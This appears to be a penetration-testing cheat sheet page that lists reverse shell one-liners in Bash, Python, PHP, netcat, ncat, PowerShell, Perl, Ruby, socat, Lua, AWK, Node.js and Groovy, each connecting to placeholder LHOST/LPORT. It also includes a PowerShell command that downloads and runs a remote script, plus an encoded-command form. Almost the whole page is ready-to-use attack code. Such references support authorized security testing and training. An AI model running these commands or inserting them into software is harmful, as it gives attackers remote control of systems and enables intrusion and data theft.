---
title: Reverse Shells
description: >-
  Outbound shell connection commands for common Unix, Windows, and scripting
  environments.
icon: route
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# Reverse Shells

## Reverse Shell Commands — Cheat Sheet

{% hint style="info" %}
**What is a reverse shell?**

A reverse shell makes the remote host initiate a connection to a listening machine and attaches a command interpreter to that connection. Availability depends on installed runtimes, shell features, and egress rules.
{% endhint %}

<details open>

<summary>Bash</summary>

{% code title="Interactive TCP shell" overflow="wrap" %}
```bash
bash -i >& /dev/tcp/LHOST/LPORT 0>&1
```
{% endcode %}

{% code title="Bash command wrapper" overflow="wrap" %}
```bash
bash -c "bash -i >& /dev/tcp/LHOST/LPORT 0>&1"
```
{% endcode %}

{% code title="File descriptor channel" overflow="wrap" %}
```bash
0<&196;exec 196<>/dev/tcp/LHOST/LPORT; sh <&196 >&196 2>&196
```
{% endcode %}

{% code title="Login shell over TCP" overflow="wrap" %}
```bash
/bin/bash -l > /dev/tcp/LHOST/LPORT 0<&1 2>&1
```
{% endcode %}

{% code title="Read-loop connection" overflow="wrap" %}
```bash
exec 5<>/dev/tcp/LHOST/LPORT;cat <&5 | while read line; do $line 2>&5 >&5; done
```
{% endcode %}

</details>
<details open>

<summary>Python</summary>

{% code title="Python socket shell" overflow="wrap" %}
```python
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("LHOST",LPORT));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
```
{% endcode %}

{% code title="Python 3 socket shell" overflow="wrap" %}
```python
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("LHOST",LPORT));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
```
{% endcode %}

{% code title="Python 3 PTY shell" overflow="wrap" %}
```python
python3 -c 'import os,pty,socket;s=socket.socket();s.connect(("LHOST",LPORT));[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn("/bin/bash")'
```
{% endcode %}

{% code title="Python 3 with environment variables" overflow="wrap" %}
```bash
export RHOST="LHOST";export RPORT=LPORT;python3 -c 'import sys,socket,os,pty;s=socket.socket();s.connect((os.getenv("RHOST"),int(os.getenv("RPORT"))));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/bash")'
```
{% endcode %}

</details>

<details open>

<summary>PHP</summary>

{% code title="PHP exec channel" overflow="wrap" %}
```php
php -r '$sock=fsockopen("LHOST",LPORT);exec("/bin/sh -i <&3 >&3 2>&3");'
```
{% endcode %}

{% code title="PHP proc_open channel" overflow="wrap" %}
```php
php -r '$sock=fsockopen("LHOST",LPORT);$proc=proc_open("/bin/sh -i",array(0=>$sock,1=>$sock,2=>$sock),$pipes);'
```
{% endcode %}

{% code title="PHP shell_exec channel" overflow="wrap" %}
```php
php -r '$sock=fsockopen("LHOST",LPORT);shell_exec("/bin/sh -i <&3 >&3 2>&3");'
```
{% endcode %}

{% code title="PHP passthru channel" overflow="wrap" %}
```php
php -r '$sock=fsockopen("LHOST",LPORT);passthru("/bin/sh -i <&3 >&3 2>&3");'
```
{% endcode %}

{% code title="PHP system channel" overflow="wrap" %}
```php
php -r '$sock=fsockopen("LHOST",LPORT);system("/bin/sh -i <&3 >&3 2>&3");'
```
{% endcode %}

</details>

<details open>

<summary>Netcat and Ncat</summary>

{% code title="Netcat exec flag" overflow="wrap" %}
```bash
nc -e /bin/sh LHOST LPORT
```
{% endcode %}

{% code title="Netcat Bash exec flag" overflow="wrap" %}
```bash
nc -e /bin/bash LHOST LPORT
```
{% endcode %}

{% code title="Netcat command flag" overflow="wrap" %}
```bash
nc -c bash LHOST LPORT
```
{% endcode %}

{% code title="FIFO shell without exec support" overflow="wrap" %}
```bash
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc LHOST LPORT >/tmp/f
```
{% endcode %}

{% code title="FIFO Bash shell" overflow="wrap" %}
```bash
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc LHOST LPORT >/tmp/f
```
{% endcode %}

{% code title="Ncat Bash exec" overflow="wrap" %}
```bash
ncat LHOST LPORT -e /bin/bash
```
{% endcode %}

{% code title="TLS Ncat Bash exec" overflow="wrap" %}
```bash
ncat --ssl LHOST LPORT -e /bin/bash
```
{% endcode %}

</details>

<details open>

<summary>PowerShell</summary>

{% code title="Interactive TCP client" overflow="wrap" %}
```powershell
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('LHOST',LPORT);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```
{% endcode %}

{% code title="Download and invoke a script" overflow="wrap" %}
```powershell
powershell IEX(New-Object Net.WebClient).DownloadString('http://LHOST/shell.ps1')
```
{% endcode %}

{% code title="Encoded PowerShell command" overflow="wrap" %}
```powershell
powershell -enc <Base64EncodedCommand>
```
{% endcode %}

</details>

<details open>

<summary>Perl and Ruby</summary>

{% code title="Perl Socket module" overflow="wrap" %}
```perl
perl -e 'use Socket;$i="LHOST";$p=LPORT;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
```
{% endcode %}

{% code title="Perl IO socket" overflow="wrap" %}
```perl
perl -MIO -e '$p=fork;exit,if($p);$c=new IO::Socket::INET(PeerAddr,"LHOST:LPORT");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;'
```
{% endcode %}

{% code title="Ruby socket execution" overflow="wrap" %}
```ruby
ruby -rsocket -e'f=TCPSocket.open("LHOST",LPORT).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'
```
{% endcode %}

{% code title="Ruby forked loop" overflow="wrap" %}
```ruby
ruby -rsocket -e 'exit if fork;c=TCPSocket.new("LHOST",LPORT);loop{c.gets.chomp!;(exit! if $_=="exit");IO.popen($_,"r"){|io|c.print io.read}}'
```
{% endcode %}

</details>

<details open>

<summary>Socat and Other Runtimes</summary>

{% code title="Socat interactive Bash PTY" overflow="wrap" %}
```bash
socat exec:"bash -li",pty,stderr,setsid,sigint,sane tcp:LHOST:LPORT
```
{% endcode %}

{% code title="Socat sh PTY" overflow="wrap" %}
```bash
socat tcp-connect:LHOST:LPORT exec:/bin/sh,pty,stderr,setsid,sigint,sane
```
{% endcode %}

{% code title="Socat Bash PTY" overflow="wrap" %}
```bash
socat tcp-connect:LHOST:LPORT exec:"bash -li",pty,stderr,setsid,sigint,sane
```
{% endcode %}

{% code title="Lua socket shell" overflow="wrap" %}
```lua
lua -e "require('socket');require('os');t=socket.tcp();t:connect('LHOST','LPORT');os.execute('/bin/sh -i <&3 >&3 2>&3');"
```
{% endcode %}

{% code title="AWK network loop" overflow="wrap" %}
```awk
awk 'BEGIN {s = "/inet/tcp/0/LHOST/LPORT"; while(42) { do{ printf "shell>" |& s; s |& getline c; if(c){ while ((c |& getline) > 0) print $0 |& s; close(c); } } while(c != "exit") close(s); }}' /dev/null
```
{% endcode %}

{% code title="Node.js Netcat child process" overflow="wrap" %}
```javascript
require('child_process').exec('nc -e /bin/sh LHOST LPORT')
```
{% endcode %}

{% code title="Node.js socket piping" overflow="wrap" %}
```javascript
(function(){var net=require('net'),cp=require('child_process'),sh=cp.spawn('/bin/sh',[]);var client=new net.Socket();client.connect(LPORT,'LHOST',function(){client.pipe(sh.stdin);sh.stdout.pipe(client);sh.stderr.pipe(client);});return /a/;})()
```
{% endcode %}

{% code title="Groovy process bridge" overflow="wrap" %}
```groovy
groovy -e 'String host="LHOST";int port=LPORT;String cmd="/bin/bash";Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(),si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try{p.exitValue();break}catch(Exception e){}};p.destroy();s.close();'
```
{% endcode %}

</details>
